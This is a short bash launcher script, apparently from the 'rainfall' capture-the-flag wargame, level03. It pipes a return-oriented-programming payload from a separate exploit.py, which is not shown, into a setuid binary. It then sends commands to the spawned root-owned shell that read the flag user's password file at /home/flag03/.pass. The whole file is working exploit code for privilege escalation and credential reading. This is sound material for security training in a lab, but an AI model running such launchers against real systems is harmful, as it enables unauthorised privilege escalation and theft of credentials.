#!/bin/bash
# rainfall level03 - armitage exploit launcher
#
# Pipes the ROP payload (exploit.py) into armitage, then feeds shell commands
# to the spawned /bin/sh. The subshell keeps stdin open long enough for the
# shell to read the commands (an immediate EOF would kill /bin/sh first).
#
#     sh launch.sh

# Resolve the exploit relative to this script so moving the tree doesn't break it.
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

EXPLOIT_PATH="${SCRIPT_DIR}/exploit.py"
TARGET="/home/level03/armitage"   # the setuid binary; fixed by the level layout
FLAG_PATH="/home/flag03/.pass"

(python3 "${EXPLOIT_PATH}"; echo "id; cat ${FLAG_PATH}; echo '=== DONE ==='") | "${TARGET}"
